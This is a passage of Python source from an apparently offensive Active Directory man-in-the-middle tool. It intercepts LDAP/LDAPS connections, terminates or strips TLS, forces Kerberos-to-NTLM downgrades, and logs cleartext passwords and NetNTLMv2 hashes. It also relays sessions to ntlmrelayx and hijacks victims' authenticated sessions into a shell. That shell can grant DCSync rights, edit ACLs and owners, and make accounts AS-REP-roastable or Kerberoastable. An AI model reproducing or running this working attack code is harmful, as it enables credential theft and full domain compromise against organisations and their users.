                tdn, 1, "msDS-AllowedToActOnBehalfOfOtherIdentity", []))
            return err or ("clear_rbcd on %s -> resultCode=%s" % (tdn, self._rc(rc)))
        if c == "grant_dcsync":
            if len(a) < 1:
                return "usage: grant_dcsync <sam>   (grants DS-Replication rights; NOT the dump)"
            sam = a[0]
            _, e1, err = self._exec(self._search_op(
                self._nc(), "(sAMAccountName=%s)" % sam, ["objectSid"]))
            if err:
                return err
            sid = self._entry_attr(e1[0], "objectSid") if e1 else None
            if not sid:
                return "principal %s not found" % sam
            _, e2, err = self._exec(self._search_op(
                self._nc(), "(objectClass=*)", ["nTSecurityDescriptor"], scope=0),
                controls=self._sd_control(4))
            if err:
                return err
            sd = self._entry_attr(e2[0], "nTSecurityDescriptor") if e2 else None
            if not sd:
                return "could not read the domain SD (need to read the DACL - rights?)"
            import uuid
            g1 = uuid.UUID("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2").bytes_le  # Get-Changes
            g2 = uuid.UUID("1131f6ad-9c07-11d1-f79f-00c04fc2dcd2").bytes_le  # Get-Changes-All
            try:
                newsd = self._sd_add_aces(sd, [self._obj_ace(sid, g1), self._obj_ace(sid, g2)])
            except Exception as e:
                return "SD rebuild failed: %s" % e
            rc, _, err = self._exec(self._modify_op(
                self._nc(), 2, "nTSecurityDescriptor", [newsd]), controls=self._sd_control(4))
            return err or ("grant_dcsync %s -> resultCode=%s  (now dump with: "
                           "secretsdump.py <dom>/%s@<dc> -just-dc)" % (sam, self._rc(rc), sam))
        if c == "add_ace":
            if len(a) < 3:
                return ("usage: add_ace <target-dn|sam> <sid|principal> "
                        "<genericall|genericwrite|writedacl|writeowner|self>")
            right = a[2].lower()
            if right not in _ACE_RIGHTS:
                return "unknown right %r (genericall|genericwrite|writedacl|writeowner|self)" % a[2]
            tdn = self._resolve(a[0])
            if not tdn:
                return "target %r not found" % a[0]
            sid = self._resolve_sid(a[1])
            if not sid:
                return "could not resolve SID/principal %r" % a[1]
            _, ents, err = self._exec(self._search_op(
                tdn, "(objectClass=*)", ["nTSecurityDescriptor"], scope=0),
                controls=self._sd_control(4))
            if err:
                return err
            sd = self._entry_attr(ents[0], "nTSecurityDescriptor") if ents else None
            if not sd:
                return "could not read nTSecurityDescriptor of %s (rights?)" % tdn
            try:
                newsd = self._sd_add_aces(sd, [self._allow_ace(sid, _ACE_RIGHTS[right])])
            except Exception as e:
                return "SD rebuild failed: %s" % e
            rc, _, err = self._exec(self._modify_op(
                tdn, 2, "nTSecurityDescriptor", [newsd]), controls=self._sd_control(4))
            return err or ("add_ace %s on %s -> resultCode=%s" % (right, tdn, self._rc(rc)))
        if c == "set_owner":
            if len(a) < 2:
                return "usage: set_owner <dn|sam> <sid|principal>"
            tdn = self._resolve(a[0])
            if not tdn:
                return "target %r not found" % a[0]
            sid = self._resolve_sid(a[1])
            if not sid:
                return "could not resolve SID/principal %r" % a[1]
            _, ents, err = self._exec(self._search_op(
                tdn, "(objectClass=*)", ["nTSecurityDescriptor"], scope=0),
                controls=self._sd_control(1))
            if err:
                return err
            sd = self._entry_attr(ents[0], "nTSecurityDescriptor") if ents else None
            if not sd:
                return "could not read the SD of %s (rights?)" % tdn
            try:
                newsd = self._sd_set_owner(sd, sid)
            except Exception as e:
                return "SD rebuild failed: %s" % e
            rc, _, err = self._exec(self._modify_op(
                tdn, 2, "nTSecurityDescriptor", [newsd]), controls=self._sd_control(1))
            return err or ("set_owner %s -> resultCode=%s" % (tdn, self._rc(rc)))
        if c in ("asreproast", "nopreauth"):
            if not a:
                return "usage: %s <user>" % c
            return self._uac(a[0], 0x400000, True, "asreproast (DONT_REQUIRE_PREAUTH)")
        if c in ("disable", "enable"):
            if not a:
                return "usage: %s <user>" % c
            return self._uac(a[0], 0x2, c == "disable", c)
        if c == "set_spn":
            if len(a) < 2:
                return "usage: set_spn <user> <spn>"
            dn = self._resolve(a[0])
            if not dn:
                return "user %r not found" % a[0]
            rc, _, err = self._exec(self._modify_op(dn, 0, "servicePrincipalName", [a[1].encode()]))
            return err or ("set_spn %s on %s -> resultCode=%s  (now Kerberoastable)"
                           % (a[1], dn, self._rc(rc)))
        return "unknown command '%s' (type 'help')" % c


# --------------------------------------------------------------------------- #
# Probes on a seized session (identity + DC info) shared by the shell
# --------------------------------------------------------------------------- #
def _entry_attr_val(m, want):
    """1st value (bytes) of the `want` attribute of a searchResultEntry, or None."""
    try:
        _, val, _ = _read_tlv(m, 0)
        _, _mid, i = _read_tlv(val, 0)
        _, opv, _ = _read_tlv(val, i)                    # searchResEntry
        _, _name, j = _read_tlv(opv, 0)                  # objectName
        _, attrs, _ = _read_tlv(opv, j)                  # PartialAttributeList
        k = 0
        while k < len(attrs):
            _, pa, k = _read_tlv(attrs, k)
            _, atype, p = _read_tlv(pa, 0)
            if atype.decode("utf-8", "replace").lower() == want.lower():
                _, vset, _ = _read_tlv(pa, p)
                _, one, _ = _read_tlv(vset, 0)
                return one
    except Exception:
        pass
    return None


def _probe_rootdse(up, lock):
    """Reads dnsHostName + defaultNamingContext from RootDSE (call as the SOLE reader of `up`).
    Used to forge an NTLM Type2 with the DC's REAL name/domain -> tools (NetExec) extract the
    info correctly (NTLM:True) instead of degrading their parsing."""
    try:
        op = _tlv(0x63, _tlv(0x04, b"") + _tlv(0x0A, b"\x00") + _tlv(0x0A, b"\x00")
                  + _ber_int(1) + _ber_int(0) + _tlv(0x01, b"\x00") + _tlv(0x87, b"objectClass")
                  + _tlv(0x30, _tlv(0x04, b"dnsHostName") + _tlv(0x04, b"defaultNamingContext")))
        with lock:
            up.sendall(_tlv(0x30, _ber_int(0x2E18) + op))
        up.settimeout(5)
        buf, entry = b"", None
        while True:
            framed = _try_frame(buf)
            if framed:
                m, buf = framed
                _, optag, _ = ldap_msg_info(m)
                if optag == 0x64:
                    entry = m
                elif optag == 0x65:
                    break
                continue
            data = up.recv(65536)
            if not data:
                break
            buf += data
        if entry:
            f = _entry_attr_val(entry, "dnsHostName")
            n = _entry_attr_val(entry, "defaultNamingContext")
            return (f.decode("utf-8", "replace") if f else None,
                    n.decode("utf-8", "replace") if n else None)
    except Exception:
        pass
    finally:
        try:
            up.settimeout(None)
        except Exception:
            pass
    return None, None


def _rewrite_mid(m, newmid):
    """Rewrites the messageID of an LDAPMessage, protocolOp (+controls) unchanged."""
    _, val, _ = _read_tlv(m, 0)
    _, _midb, i = _read_tlv(val, 0)
    return _tlv(0x30, _ber_int(newmid) + val[i:])


def _extresp_value(m):
    """responseValue [11] (0x8B) of an LDAP extendedResponse, or None."""
    try:
        _, val, _ = _read_tlv(m, 0)
        _, _mid, i = _read_tlv(val, 0)
        tag, op, _ = _read_tlv(val, i)
        if tag != 0x78:
            return None
        j, out = 0, None
        while j < len(op):
            t, v, j = _read_tlv(op, j)
            if t == 0x8B:
                out = v.decode("utf-8", "replace")
        return out
    except Exception:
        return None


def _probe_whoami(up, lock):
    """LDAP_SERVER_WHO_AM_I on the seized session (call when you are the SOLE reader of `up`,
    just before handing it over to the consumer). Returns 'u:DOMAIN\\user' or None."""
    try:
        op = _tlv(0x77, _tlv(0x80, b"1.3.6.1.4.1.4203.1.11.3"))
        with lock:
            up.sendall(_tlv(0x30, _ber_int(0x2E17) + op))
        up.settimeout(5)
        buf = b""
        while True:
            framed = _try_frame(buf)
            if framed:
                m, buf = framed
                _, optag, _ = ldap_msg_info(m)
                if optag == 0x78:
                    return _extresp_value(m) or None
                continue
            data = up.recv(65536)
            if not data:
                return None
            buf += data
    except Exception:
        return None
    finally:
        try:
            up.settimeout(None)
        except Exception:
            pass


# --------------------------------------------------------------------------- #
# Pool of seized sessions: per-session multiplexer + registry + keepalive
# --------------------------------------------------------------------------- #
class HijackedSession:
    """A seized LDAP session + multiplexer: ONE reader of `up`, demux by messageID,
    synchronous muxed execute() for the shell, anti-idle keepalive, and metadata (identity,
    source, age). The reader demultiplexes responses by messageID into queues; execute()
    shares the socket with the keepalive (lock + mid matching)."""

    def __init__(self, sid, up, lock, domain, peer, identity):
        self.sid = sid
        self.up = up
        self.lock = lock
        self.domain = domain or ""
        self.peer = peer
        self.identity = identity or "(unknown)"
        self.at = time.monotonic()
        self.alive = True
        self._mid = 0x3000
        self._mid_lock = threading.Lock()
        self._waiters = {}
        self._wlock = threading.Lock()
        # Domain NC read NOW (sole reader, before starting the reader thread) -> default base
        # DN. Falls back to the NTLM domain (Type3) if the RootDSE returns nothing.
        fqdn, nc = _probe_rootdse(up, lock)
        self.dc_fqdn = fqdn
        self.nc = nc or (",".join("DC=" + x for x in self.domain.split(".")) if self.domain else "")
        log.debug("[HIJACK] session #%d DC info: fqdn=%s nc=%s", sid, fqdn, self.nc)
        threading.Thread(target=self._reader, daemon=True).start()
        threading.Thread(target=self._keepalive, daemon=True).start()

    def age(self):
        return int(time.monotonic() - self.at)

    def _alloc_mid(self):
        with self._mid_lock:
            self._mid += 1
            if self._mid > 0x7ffffffe:
                self._mid = 0x3000
            return self._mid

    def _register(self, umid):
        q = queue.Queue()
        with self._wlock:
            self._waiters[umid] = q
        return q

    def _unregister(self, umid):
        with self._wlock:
            self._waiters.pop(umid, None)

    def _reader(self):
        buf = b""
        err = None
        while True:
            framed = _try_frame(buf)
            if framed:
                m, buf = framed
                mid, _, _ = ldap_msg_info(m)
                with self._wlock:
                    q = self._waiters.get(mid)
                if q is not None:
                    q.put(m)
                continue
            try:
                data = self.up.recv(65536)
            except Exception as e:
                err = e
                data = b""
            if not data:
                self.alive = False
                with self._wlock:
                    waiters = list(self._waiters.values())
                for q in waiters:
                    q.put(None)
                cause = ("recv error: %r" % err) if err else "clean EOF (DC sent FIN)"
                log.warning("[HIJACK] session #%d (%s @ %s) ended after %ds -> %s",
                            self.sid, self.identity, self.peer, self.age(), cause)
                return
            buf += data

    def execute(self, op_ber, controls=b""):
        """Emits {messageID, op, controls?} on the seized session and collects the muxed
        response (shares the socket with the keepalive: lock + demux by messageID via the
        reader). Returns (resultCode|None, [searchResEntry...], error|None).
        searchResultReference (0x73) referrals are ignored."""
        if not self.alive:
            return None, [], "session #%d is dead (DC closed the connection)" % self.sid
        umid = self._alloc_mid()
        q = self._register(umid)
        entries = []
        try:
            with self.lock:
                self.up.sendall(_tlv(0x30, _ber_int(umid) + op_ber + controls))
            while True:
                m = q.get()
                if m is None:
                    return None, entries, "DC connection closed (session lost)"
                _, optag, rc = ldap_msg_info(m)
                if optag == 0x64:                   # searchResEntry (non terminal)
                    entries.append(m)
                    continue
                if optag == 0x73:                   # searchResultReference -> ignored (other NC)
                    continue
                return rc, entries, None            # searchResDone/add/modify/ext -> terminal
        except Exception as e:
            return None, entries, "exec error: %s" % e
        finally:
            self._unregister(umid)

    def _keepalive(self, interval=60):
        """RootDSE search (base, 1 attr) every `interval` s -> keeps the session under the
        DC's MaxConnIdleTime (900 s by default). Negligible cost and noise."""
        rootdse = _tlv(0x63, _tlv(0x04, b"") + _tlv(0x0A, b"\x00") + _tlv(0x0A, b"\x00")
                       + _ber_int(1) + _ber_int(0) + _tlv(0x01, b"\x00")
                       + _tlv(0x87, b"objectClass")
                       + _tlv(0x30, _tlv(0x04, b"defaultNamingContext")))
        while self.alive:
            for _ in range(interval):               # 1s wakeup to exit quickly if the session dies
                if not self.alive:
                    return
                time.sleep(1)
            if not self.alive:
                return
            umid = self._alloc_mid()
            q = self._register(umid)
            try:
                with self.lock:
                    self.up.sendall(_tlv(0x30, _ber_int(umid) + rootdse))
                while True:
                    r = q.get(timeout=30)
                    if r is None:
                        return
                    _, ro, _ = ldap_msg_info(r)
                    if ro not in (0x64, 0x73):
                        break
                log.debug("[HIJACK] session #%d keepalive ok (age %ds)", self.sid, self.age())
            except Exception:
                pass
            finally:
                self._unregister(umid)


class HijackRegistry:
    """Shared registry of seized sessions: dedup by **identity** (1 session per unique account
    -- several different accounts from the same machine are all seized), session pool, and
    active-session selection for the interactive shell.

    A Kerberos identity is only known AFTER the seize (encrypted ticket): we therefore seize
    every connection to read its `whoami`, then keep only one session per identity. If a source
    only produces duplicates (e.g. reconnections of the same account), we switch it to
    `passthrough` so we stop breaking its connections in a loop."""

    def __init__(self):
        self._lock = threading.Lock()
        self._sessions = {}                 # sid -> HijackedSession
        self._identities = set()            # identities already in the pool (per-user dedup)
        self._passthrough = set()           # sources "mined enough" -> let through (transparent)
        self._next = 0
        self._active = None

    def identity_seen(self, identity):
        with self._lock:
            return bool(identity) and identity in self._identities

    def is_passthrough(self, peer):
        with self._lock:
            return peer in self._passthrough

    def mark_passthrough(self, peer):
        with self._lock:
            self._passthrough.add(peer)

    def new_sid(self):
        with self._lock:
            self._next += 1
            return self._next

    def add(self, mux):
        with self._lock:
            self._sessions[mux.sid] = mux
            if mux.identity:
                self._identities.add(mux.identity)
            if self._active is None:
                self._active = mux.sid

    def active(self):
        with self._lock:
            s = self._sessions.get(self._active)
            if s and s.alive:
                return s
            for sid in sorted(self._sessions, reverse=True):    # fallback: the most recent alive
                if self._sessions[sid].alive:
                    self._active = sid
                    return self._sessions[sid]
            return None

    def set_active(self, sid):
        with self._lock:
            s = self._sessions.get(sid)
            if s and s.alive:
                self._active = sid
                return True
            return False

    def snapshot(self):
        with self._lock:
            act = self._active
            return [(s.sid, s.identity, s.peer, s.age(), s.alive, s.sid == act)
                    for s in sorted(self._sessions.values(), key=lambda x: x.sid)]


REG = HijackRegistry()


# --------------------------------------------------------------------------- #
# Connection
# --------------------------------------------------------------------------- #
class LdapConn(threading.Thread):
    server_ctx = None      # ESC17 SSLContext (fallback / SNI)
    certstore = None       # CertStore -> cert selection by DC IP
    strip = False
    relay_to = None        # (host, port) of the ntlmrelayx ldaprelayserver (PR #2026)
    spnego_downgrade = False  # force Kerberos->NTLM (angle 3, mechListMIC gamble)
    shell_mode = False        # --ldap-shell: multi-session interactive shell (NTLM AND Kerberos,
                              #   seize deferred until the post-bind no-seal check)
    keep_hijack = False       # --keep-hijack: seize EVERY connection (default: 1 per identity)
    ldap_shell = None         # shared LdapShell instance (multi-session seize consumer)
    _seen = set()

    def __init__(self, client_sock):
        super().__init__(daemon=True)
        self.client = client_sock
        self.srv_challenge = None      # NTLM Type2 challenge (for NetNTLMv2)
        self._up_lock = threading.Lock()
        self._bind_is_anon = True      # we ONLY seize on a credentialed bind
        self._bind_signed = False      # NTLM sign/seal flags (hint; the judge is the framing)
        self._armed = False            # credentialed bind seen -> the shell seizes the connection
        self._saw_cred_bind = False    # credentialed bind (simple/PLAIN/Kerberos/NTLM) seen -> beta
        self._beta_decided = False     # post-bind seal verdict rendered (beta)
        self._pump_exited = threading.Event()  # handoff: the pump releases `up` before the seize
        self._spnego_downgraded = False   # krb->NTLM downgrade already applied (1x/conn)
        self._auth_logged = False      # [AUTH] summary already logged for this connection
        self._domain = None            # captured domain (Type3) -> default base DN
        self._seized = False           # session seized by the shell -> we release the connection

    def _orig_dst(self):
        data = self.client.getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)
        return socket.inet_ntoa(data[4:8]), int.from_bytes(data[2:4], "big")

    def _emit(self, r, peer):
        if r[0] == "simple":
            key = ("s", r[1], r[2])
            if key in self._seen:
                return
            self._seen.add(key)
            cred.info("  >>> [LDAP] simple bind  %s : %s   (host=%s)", r[1], r[2], peer)
        elif r[0] == "plain":
            key = ("p", r[1], r[2])
            if key in self._seen:
                return
            self._seen.add(key)
            cred.info("  >>> [LDAP] SASL PLAIN  %s : %s   (host=%s)", r[1], r[2], peer)
        # SASL case (GSS-SPNEGO): the per-connection [AUTH] summary handles it (see _auth_summary)

    def _auth_summary(self, r, peer):
        """One clear line per connection: real mechanism + downgrade status."""
        if self._auth_logged or not r:
            return
        self._auth_logged = True
        kind = r[0] if r[0] in ("simple", "plain") else (r[3] if len(r) > 3 else "sasl")
        key = ("auth", peer, kind, self.spnego_downgrade)   # 1 line per (host, mechanism)
        if key in self._seen:
            return
        self._seen.add(key)
        if r[0] == "simple":
            log.info("[AUTH] %s : SIMPLE bind -> CLEARTEXT password captured", peer)
            return
        if r[0] == "plain":
            log.info("[AUTH] %s : SASL PLAIN -> CLEARTEXT password captured", peer)
            return
        inner = r[3] if len(r) > 3 else ""
        if inner == "Kerberos":
            if self.spnego_downgrade:
                log.info("[AUTH] %s : KERBEROS detected -> forced DOWNGRADE to NTLM "
                         "(captures NetNTLMv2 if the client has NTLM creds)", peer)
            else:
                log.info("[AUTH] %s : KERBEROS -> nothing to capture "
                         "(--spnego-downgrade to force NTLM)", peer)
        elif inner == "NTLM":
            log.info("[AUTH] %s : NTLM%s -> NetNTLMv2 capture",
                     " (after downgrade)" if self._spnego_downgraded else " native", peer)
        else:
            log.info("[AUTH] %s : SASL %s", peer, r[2])

    @staticmethod
    def _up_tls(sock):
        return upstream_context().wrap_socket(sock, server_hostname=None)

    def _open_upstream(self, real_ip, port, tls):
        """Opens the upstream leg: ntlmrelayx (cleartext) if --relay-to, otherwise the real DC.
        The connect timeout (15 s) must NOT remain on the socket: otherwise a blocking recv
        raises socket.timeout after 15 s of inactivity and kills a seized session."""
        if self.relay_to:
            sock = socket.create_connection(self.relay_to, timeout=15)
            sock.settimeout(None)
            return sock
        sock = socket.create_connection((real_ip, port), timeout=15)
        sock.settimeout(None)                          # -> blocking recv (durable session)
        return self._up_tls(sock) if tls else sock

    def _read_one(self, sock, buf):
        while True:
            framed = _try_frame(buf)
            if framed:
                return framed
            data = sock.recv(65536)
            if not data:
                return None, buf
            buf += data

    def run(self):
        peer = self.client.getpeername()[0]
        try:
            real_ip, real_port = self._orig_dst()
        except Exception as e:
            log.debug("SO_ORIGINAL_DST failed (%s)", e)
            self.client.close()
            return
        try:
            if real_port == 636:
                self._ldaps(real_ip, peer)
            else:
                self._starttls(real_ip, real_port, peer)
        except Exception as e:
            log.debug("[LDAP] %s end/error: %s", peer, e)
        finally:
            try:
                self.client.close()
            except Exception:
                pass

    def _ldaps(self, real_ip, peer):
        dest = "ntlmrelayx" if self.relay_to else "DC"
        log.info("[LDAP] %s : LDAPS 636 - TLS termination (ESC17) -> %s", peer, dest)
        tls_cli = self.certstore.context_for_ip(real_ip).wrap_socket(
            self.client, server_side=True)
        up = self._open_upstream(real_ip, 636, tls=True)
        self._relay(tls_cli, up, peer)

    def _starttls(self, real_ip, real_port, peer):
        cli = self.client
        msg, buf = self._read_one(cli, b"")
        if msg is None:
            return

        if _is_starttls(msg):
            # relay: we answer the StartTLS ourselves, encrypt on the client side
            # (ESC17), then forward the decrypted LDAP to the ldaprelayserver.
            if self.relay_to:
                log.info("[LDAP] %s : StartTLS -> upgrade (ESC17) -> ntlmrelayx", peer)
                cli.sendall(_starttls_success(msg))
                tls_cli = self.certstore.context_for_ip(real_ip).wrap_socket(
                    cli, server_side=True)
                up = socket.create_connection(self.relay_to, timeout=15)
                self._relay(tls_cli, up, peer)
                return
            dc = socket.create_connection((real_ip, real_port), timeout=15)
            if self.strip:
                log.info("[LDAP] %s : StartTLS -> STRIP (cleartext downgrade)", peer)
                cli.sendall(_starttls_fail(msg))
                self._relay(cli, dc, peer, initial=buf)   # cleartext bind expected
                return
            dc.sendall(msg)                                # relays the StartTLS to the DC
            resp, _ = self._read_one(dc, b"")
            if resp:
                cli.sendall(resp)
            if resp and _result_code(resp) == 0:
                log.info("[LDAP] %s : StartTLS -> upgrade TLS (MITM ESC17)", peer)
                tls_cli = self.certstore.context_for_ip(real_ip).wrap_socket(
                    cli, server_side=True)
                tls_dc = self._up_tls(dc)
                self._relay(tls_cli, tls_dc, peer)
            else:
                log.warning("[LDAP] %s : StartTLS refused by the DC", peer)
                self._relay(cli, dc, peer)
        else:
            dest = "ntlmrelayx" if self.relay_to else "DC"
            log.info("[LDAP] %s : cleartext LDAP 389 -> %s", peer, dest)
            up = self._open_upstream(real_ip, real_port, tls=False)
            self._relay(cli, up, peer, initial=msg + buf)

    def _relay(self, cli, up, peer, initial=b""):
        """client->up: RAW forwarding (under lock) - never gate by framing, otherwise the
        post-bind SASL-sealed traffic (non-LDAP) blocks the connection. Injection stays safe:
        it happens at the bindResponse moment, when the client is waiting (so not emitting), so
        no client message is cut in two. We frame a COPY only to observe binds / NTLM."""
        threading.Thread(target=self._pump_server, args=(up, cli, peer),
                         daemon=True).start()
        buf = b""
        rw_buf = b""                                   # accumulation of the 1st bind (SPNEGO rewrite)
        pending = initial
        need_rewrite = self.spnego_downgrade          # rewrites the 1st bind (NTLM-only offer)
        while True:
            if pending:
                data, pending = pending, b""
            else:
                data = cli.recv(65536)
                if not data:
                    break
            if self._seized:                 # the shell seized the connection -> ignore the victim
                continue
            # SPNEGO downgrade phase: we BUFFER until we have the complete bind (the Kerberos
            # AP-REQ can be fragmented across several segments, especially under TLS/636),
            # then we rewrite ONE complete bind PDU, then go raw.
            if need_rewrite:
                rw_buf += data
                framed = _try_frame(bytes(rw_buf))
                if not framed:
                    continue                           # bind not yet complete -> we wait
                need_rewrite = False
                m, rest = framed
                m2 = self._maybe_spnego_downgrade(m, peer)
                with self._up_lock:
                    up.sendall(m2)
                self._client_pdu(m, peer, up)
                if rest:
                    pending = rest                     # remainder handled raw on the next round
                continue
            # 1st client PDU AFTER a successful credentialed bind -> reveals the seal.
            # We inspect BEFORE forwarding: if it is cleartext LDAP (0x30), the session has NO
            # GSS sign/seal layer (the client relies on TLS, which we own) -> we ride the
            # session (Kerberos included, MIC never touched). Otherwise = sealed.
            if self.shell_mode and self._armed and not self._beta_decided:
                self._beta_decided = True
                if data[:1] != b"\x30":                # sealed -> capture-only (transparent relay)
                    log.warning("[HIJACK] %s : post-bind SEALED (GSS sign/seal active) -> hijack "
                                "impossible without the session key; capture-only. "
                                "(--spnego-downgrade to grab the NetNTLMv2 hash instead)", peer)
                elif not self.keep_hijack and REG.is_passthrough(peer):
                    log.info("[HIJACK] %s already mined -> passing this connection through "
                             "transparently (victim keeps working)", peer)
                    try:
                        up.settimeout(None)            # normal relay: no more handoff polling
                    except Exception:
                        pass
                    # fall-through -> up.sendall(data): transparent MITM, the victim works again
                else:                                  # cleartext LDAP -> no GSS seal -> seize
                    log.warning("[HIJACK] %s : post-bind CLEARTEXT (no GSS seal over TLS) -> "
                                "HIJACKABLE -> seizing (mechListMIC untouched, AP-REQ verbatim)",
                                peer)
                    self._seized = True
                    self._pump_exited.wait(3)          # the pump releases `up` (sole reader after)
                    try:
                        up.settimeout(None)
                    except Exception:
                        pass
                    # We read the identity (encrypted Kerberos -> known only AFTER the seize) then
                    # dedup PER ACCOUNT: an account already in the pool is not added again.
                    identity = _probe_whoami(up, self._up_lock)
                    if not self.keep_hijack and REG.identity_seen(identity):
                        REG.mark_passthrough(peer)     # this source only produces a duplicate
                        log.info("[HIJACK] %s : identity %s already hijacked -> dropping duplicate "
                                 "(source now pass-through)", peer, identity)
                        return                         # release: run() closes cli, `up` (dup) GC'd
                    self.ldap_shell.attach(up, self._up_lock, self._domain, peer, identity)
                    # We CLOSE the victim connection (return -> run() closes cli): its app takes
                    # a clean disconnect -> reconnects -> dedup -> transparent.
                    # `up` survives (held by the mux/pool).
                    return
            with self._up_lock:
                up.sendall(data)
            buf += data
            msgs, buf = _iter_ldap(buf)
            sealed = bool(buf and buf[:1] != b"\x30")   # non-LDAP remainder = SASL sealed
            if sealed:
                buf = b""
            for m in msgs:
                self._client_pdu(m, peer, up)

    def _client_pdu(self, m, peer, up):
        """Observes a client PDU (bind/NTLM): credential capture + [AUTH] summary."""
        r = parse_bind(m)
        if r:
            self._auth_summary(r, peer)
            self._emit(r, peer)
            # credentialed bind (not anonymous) -> eligible for beta riding, regardless of the
            # mechanism (simple/PLAIN password, or GSS Kerberos/NTLM).
            if r[0] in ("simple", "plain") and len(r) > 2 and r[1] and r[2]:
                self._saw_cred_bind = True
            elif r[0] == "sasl" and len(r) > 3 and r[3] in ("Kerberos", "NTLM"):
                self._saw_cred_bind = True
        self._scan_ntlm(m, peer, from_client=True)

    def _maybe_spnego_downgrade(self, m, peer):
        """Angle 3: rewrites the SPNEGO NegTokenInit to offer ONLY NTLM (removes krb5 and the
        optimistic mechToken) -> the DC replies 'NTLM' -> the client falls back to NTLM ->
        NetNTLMv2 capturable + session injectable. Fails if the client enforces a mechListMIC
        (which it computes over its original list)."""
        if self._spnego_downgraded:
            return m
        r = parse_bind(m)
        if not (r and r[0] == "sasl" and len(r) > 3 and r[3] == "Kerberos"):
            return m
        try:
            _, val, _ = _read_tlv(m, 0)
            _, _mid, i = _read_tlv(val, 0)
            mid_tlv = val[:i]                           # reuses the messageID
            NTLM_OID = bytes([0x06, 0x0A, 0x2B, 0x06, 0x01, 0x04, 0x01,
                              0x82, 0x37, 0x02, 0x02, 0x0A])   # 1.3.6.1.4.1.311.2.2.10
            SPNEGO_OID = bytes([0x06, 0x06, 0x2B, 0x06, 0x01, 0x05, 0x05, 0x02])
            inner = _tlv(0xA0, _tlv(0x30, _tlv(0xA0, _tlv(0x30, NTLM_OID))))  # negTokenInit
            gss = _tlv(0x60, SPNEGO_OID + inner)        # initial GSS token
            sasl = _tlv(0xA3, _tlv(0x04, b"GSS-SPNEGO") + _tlv(0x04, gss))
            op = _tlv(0x60, _ber_int(3) + _tlv(0x04, b"") + sasl)   # bindRequest [APP 0]
            new = _tlv(0x30, mid_tlv + op)
        except Exception as e:
            log.debug("[SPNEGO] rewrite failed (%s) -> pass-through", e)
            return m
        self._spnego_downgraded = True
        log.warning("[SPNEGO] %s : Kerberos->NTLM downgrade (NTLM-only offer) - captures "
                    "NetNTLMv2 if the client falls back to NTLM; FAILS if mechListMIC enforced",
                    peer)
        return new

    def _pump_server(self, src, dst, peer):
        """up->client. Normal mode: raw pump + NTLM Type2 scan.
        Shell mode (--ldap-shell): frames the CLEARTEXT LDAP and ARMS on a credentialed
        bindResponse (NTLM or Kerberos), but does NOT seize here: _relay decides (based on the
        post-bind seal, then reads the identity and dedups per account). The pump steps aside
        cleanly (polls _seized + _pump_exited) to leave `up` to the shell."""
        buf = b""
        if self.shell_mode:
            src.settimeout(0.5)                        # wakes the pump to watch for the handoff
        try:
            while True:
                if self.shell_mode and self._seized:   # _relay seized -> release `up` to the shell
                    self._pump_exited.set()
                    return
                try:
                    data = src.recv(65536)
                except socket.timeout:
                    continue
                if not data:
                    break
                if not self.shell_mode:
                    dst.sendall(data)
                    buf += data
                    msgs, buf = _iter_ldap(buf)
                    if buf and buf[:1] != b"\x30":
                        buf = b""
                    for m in msgs:
                        self._scan_ntlm(m, peer, from_client=False)
                    continue
                # --- shell mode: we ARM on the credentialed bindResponse; the actual seize
                # (after the no-seal check) is done by _relay, never here. ---
                buf += data
                if buf[:1] != b"\x30":                 # no longer cleartext LDAP (sealed) -> raw
                    dst.sendall(buf)
                    buf = b""
                    continue
                msgs, buf = _iter_ldap(buf)
                out = b""
                for m in msgs:
                    self._scan_ntlm(m, peer, from_client=False)
                    mid, optag, rc = ldap_msg_info(m)
                    out += m
                    credentialed = (optag == 0x61 and rc == 0
                                    and (not self._bind_is_anon or self._saw_cred_bind))
                    if not self._armed and credentialed:
                        self._armed = True
                        # credentialed bind succeeded (MIC intact, no corruption). We do NOT seize
                        # here: _relay first confirms the post-bind is cleartext (no GSS seal),
                        # then reads the identity and dedups per account.
                        log.warning("[HIJACK] %s : credentialed bind OK (mech=%s) -> armed; "
                                    "waiting on post-bind traffic to confirm no GSS seal",
                                    peer, "GSS/Kerberos-or-NTLM" if self._saw_cred_bind else "NTLM")
                if buf and buf[:1] != b"\x30":         # sealed remainder -> raw pass-through
                    out += buf
                    buf = b""
                if out:
                    dst.sendall(out)
        except Exception as e:
            log.debug("[LDAP] pump_server err: %s", e)

    def _scan_ntlm(self, msg, peer, from_client):
        ntlm = ntlm_message(msg)
        if not ntlm or len(ntlm) < 12:
            return
        mtype = int.from_bytes(ntlm[8:12], "little")
        if mtype == 2 and len(ntlm) >= 32:            # Type2 (server challenge)
            self.srv_challenge = ntlm[24:32]
            try:                                       # DNS domain via AV_PAIRs (base DN search)
                ti_len = int.from_bytes(ntlm[40:42], "little")
                ti_off = int.from_bytes(ntlm[44:48], "little")
                ti = ntlm[ti_off:ti_off + ti_len]
                j = 0
                while j + 4 <= len(ti):
                    av_id = int.from_bytes(ti[j:j + 2], "little")
                    av_len = int.from_bytes(ti[j + 2:j + 4], "little")
                    if av_id == 0x0004:                # MsvAvDnsDomainName
                        self._domain = ti[j + 4:j + 4 + av_len].decode("utf-16-le", "replace")
                        break
                    if av_id == 0x0000:
                        break
                    j += 4 + av_len
            except Exception:
                pass
        elif mtype == 3 and from_client:              # Type3 (client response)
            try:                                       # credentialed or anonymous bind (empty NT)?
                nt_len = int.from_bytes(ntlm[20:22], "little")
                u_len = int.from_bytes(ntlm[36:38], "little")
                self._bind_is_anon = (nt_len == 0 or u_len == 0)
                # NegotiateFlags (offset 60): SIGN=0x10 / SEAL=0x20 -> session key required
                flags = int.from_bytes(ntlm[60:64], "little") if len(ntlm) >= 64 else 0
                self._bind_signed = bool(flags & 0x30)
            except Exception:
                pass
            self._emit_ntlmv2(ntlm, peer)

    def _emit_ntlmv2(self, ntlm, peer):
        if not self.srv_challenge:
            return
        try:
            nt_len = int.from_bytes(ntlm[20:22], "little")
            nt_off = int.from_bytes(ntlm[24:28], "little")
            nt = ntlm[nt_off:nt_off + nt_len]
            if len(nt) < 16:
                return
            ntproof, blob = nt[:16], nt[16:]
            d_off = int.from_bytes(ntlm[32:36], "little")
            d_len = int.from_bytes(ntlm[28:30], "little")
            u_off = int.from_bytes(ntlm[40:44], "little")
            u_len = int.from_bytes(ntlm[36:38], "little")
            domain = ntlm[d_off:d_off + d_len].decode("utf-16-le", "replace")
            user = ntlm[u_off:u_off + u_len].decode("utf-16-le", "replace")
        except Exception:
            return
        key = ("n", user, domain, ntproof.hex())
        if key in self._seen:
            return
